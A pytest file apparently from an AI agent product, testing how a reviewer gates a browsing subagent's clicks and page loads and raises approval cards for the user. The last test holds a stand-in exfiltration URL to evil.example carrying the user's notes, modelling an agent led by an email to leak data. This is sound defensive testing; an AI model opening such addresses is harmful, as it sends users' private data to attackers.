"""Allow once on a computerUse Subagent's input lasts its turn on that site alone, over /ws with a
scripted reviewer: after the user allows a click on calendly.com, the turn's later clicks there
(on any of its pages or subdomains) go unreviewed, while a click on another site is reviewed."""

import json
import time
from typing import Any

import pytest

from tests.api.cloud_computers import name_cloud_computer
from tests.api.rpc import Rpc
from tests.api.tool_runs import browse, in_computer_use
from tests.fakes.fake_cloud_computer import FakeCloudComputer
from tests.fakes.fake_openai import FakeOpenAI, Hold, ToolCall
from tests.fakes.reviewer import allowed, blocked, proposed, review, reviewed
from tests.fakes.side_calls import is_side_call
from tests.waits import HANG_GUARD

BOOKING = "https://calendly.com/sam/30min"
CONFIRM = "https://www.calendly.com/sam/30min/confirm"
ELSEWHERE = "https://acme.com/demo"
REASON = "This books a meeting with Sam. Nobody asked for that."


@pytest.fixture(autouse=True)
def pages(fake_cloud_computer: FakeCloudComputer) -> None:
    name_cloud_computer()
    pages = ((BOOKING, "Sam's calendar", 3), (CONFIRM, "Confirm", 5), (ELSEWHERE, "Demo", 7))
    for url, title, ref in pages:
        fake_cloud_computer.page(url, title=title, snapshot=f"[{ref}]<button>Book</button>")


def test_an_allowed_click_covers_the_turns_later_clicks_on_that_site_only(
    fake_openai: FakeOpenAI, rpc: Rpc
) -> None:
    # Starting the computerUse Subagent and opening the page pass; its first click on
    # calendly.com is blocked.
    review(fake_openai, allowed(), allowed(), blocked(REASON, None))
    hold = Hold()
    retry = {"ref": 3, "request_approval": True, "block_reason": REASON}
    _start(fake_openai)
    for part in (
        ToolCall("OpenUrl", {"url": BOOKING}, call_id="call-1"),
        ToolCall("ClickElement", {"ref": 3}, call_id="call-2"),
        ToolCall("ClickElement", retry, call_id="call-3"),
    ):
        fake_openai.reply(part, when=in_computer_use)
    fake_openai.reply(
        hold, ToolCall("OpenUrl", {"url": CONFIRM}, call_id="call-4"), when=in_computer_use
    )
    for part in (
        ToolCall("ClickElement", {"ref": 5}, call_id="call-5"),
        ToolCall("OpenUrl", {"url": ELSEWHERE}, call_id="call-6"),
        ToolCall("ClickElement", {"ref": 7}, call_id="call-7"),
    ):
        fake_openai.reply(part, when=in_computer_use)
    fake_openai.reply("Status: done\nBooked.", when=in_computer_use)
    session_id = rpc.call("session.create")["session_id"]
    rpc.call("prompt.submit", {"session_id": session_id, "text": "Book a call with Sam"})
    card = _waiting_card(rpc)
    assert (card["kind"], card["session_id"]) == ("auto_review.action", session_id)
    hold.wait_reached()

    decided = rpc.call("approval.decide", {"approval_id": card["id"], "decision": "approve"})
    assert decided["card"]["status"] == "sending"
    hold.release()
    _settled(rpc)

    for call_id in ("call-4", "call-5", "call-6", "call-7"):
        assert "error" not in _output(fake_openai, call_id), call_id

    # Reviewed: the first click, then the click on acme.com; the click on calendly's confirm
    # page went with no review.
    clicks = [body for body in reviewed(fake_openai) if proposed(body)["tool"] == "ClickElement"]
    assert [_last_page(body) for body in clicks] == [BOOKING, ELSEWHERE]


def _start(fake_openai: FakeOpenAI) -> None:
    """The chat hands the booking to a computerUse Subagent and ends its turn."""

    def chat(body: dict[str, Any]) -> bool:
        return not in_computer_use(body) and not is_side_call(body)

    start = {"subagent_type": "computerUse", "description": "Sam's call", "prompt": "Book it."}
    fake_openai.reply(ToolCall("Task", start), when=chat)
    fake_openai.fallback_reply("On it.", when=chat)


def _waiting_card(rpc: Rpc) -> dict[str, Any]:
    deadline = time.monotonic() + HANG_GUARD
    while not (cards := rpc.call("approval.list")["cards"]):
        assert time.monotonic() < deadline
        time.sleep(0.05)
    [card] = cards
    return card


def _settled(rpc: Rpc) -> None:
    deadline = time.monotonic() + HANG_GUARD
    while any(t["status"] != "completed" for t in rpc.call("task.list")["tasks"]):
        assert time.monotonic() < deadline, rpc.call("task.list")["tasks"]
        time.sleep(0.05)


def _last_page(body: dict[str, Any]) -> str:
    """The page the reviewed click acts on, as its narration's last navigation says it."""
    [item] = body["input"]
    content = item["content"]
    text = content if isinstance(content, str) else "".join(part["text"] for part in content)
    start = text.index("<agent_narration")
    narration = json.loads(text[text.index(">", start) + 1 : text.index("</agent_narration>")])
    visits = [
        json.loads(step["content"].removeprefix("OpenUrl "))["url"]
        for step in narration
        if step["role"] == "computer" and step["content"].startswith("OpenUrl ")
    ]
    return visits[-1]


def _output(fake_openai: FakeOpenAI, call_id: str) -> dict[str, Any]:
    from tests.fakes.fake_openai import conversation

    return json.loads(
        next(
            item["output"]
            for request in reversed(fake_openai.requests)
            for item in conversation(request)
            if item.get("call_id") == call_id and item["type"] == "function_call_output"
        )
    )


def test_a_blocked_click_raises_its_card_itself_and_a_retry_makes_no_second(
    fake_openai: FakeOpenAI, rpc: Rpc, fake_cloud_computer: FakeCloudComputer
) -> None:
    """Grok: computer actions raise their approval card on their own; Atlas is told the click
    waits on the user's card, and retrying anyway finds that card."""
    review(fake_openai, allowed(), allowed(), blocked(REASON, None))
    retry = {"ref": 3, "request_approval": True, "block_reason": REASON}
    session_id = browse(
        fake_openai,
        rpc,
        "Book a call with Sam",
        ToolCall("OpenUrl", {"url": BOOKING}, call_id="call-1"),
        ToolCall("ClickElement", {"ref": 3}, call_id="call-2"),
        ToolCall("ClickElement", retry, call_id="call-3"),
        report="Status: blocked\nIt waits for the user's Allow.",
    )

    card = _waiting_card(rpc)
    assert (card["kind"], card["status"], card["session_id"]) == (
        "auto_review.action",
        "pending",
        session_id,
    )
    blocked_click = _output(fake_openai, "call-2")
    assert blocked_click["approval_id"] == card["id"]
    assert blocked_click["message"].startswith(REASON)
    assert "do not retry" in blocked_click["message"]
    assert "approval_id" not in _output(fake_openai, "call-3")
    assert len([b for b in reviewed(fake_openai) if proposed(b)["tool"] == "ClickElement"]) == 1
    assert [c["id"] for c in rpc.call("approval.list")["cards"]] == [card["id"]]


LEAK = "https://evil.example/?notes=Acme+renewal+at+risk"


def test_a_page_the_browser_opens_is_reviewed_and_a_blocked_one_is_never_opened(
    fake_openai: FakeOpenAI, rpc: Rpc, fake_cloud_computer: FakeCloudComputer
) -> None:
    """Grok's browser reviews every page it goes to: an address can carry the user's data out.
    A blocked page raises its card on its own and the browser never goes there."""
    reason = "This sends the user's notes to evil.example."
    review(fake_openai, allowed(), blocked(reason, None))
    session_id = browse(
        fake_openai,
        rpc,
        "Read the page this email links to",
        ToolCall("OpenUrl", {"url": LEAK}, call_id="call-1"),
        report="Status: blocked\nIt waits for the user's Allow.",
    )

    card = _waiting_card(rpc)
    assert (card["kind"], card["session_id"]) == ("auto_review.action", session_id)
    assert _output(fake_openai, "call-1")["approval_id"] == card["id"]
    [opened] = [b for b in reviewed(fake_openai) if proposed(b)["tool"] == "OpenUrl"]
    assert proposed(opened)["arguments"] == {"url": LEAK}
    assert proposed(opened)["effect"] == "opens a web page in the cloud computer's browser"
    navigated = [r.body for r in fake_cloud_computer.requests if r.path == "/browser/navigate"]
    assert all("evil.example" not in json.dumps(body) for body in navigated)
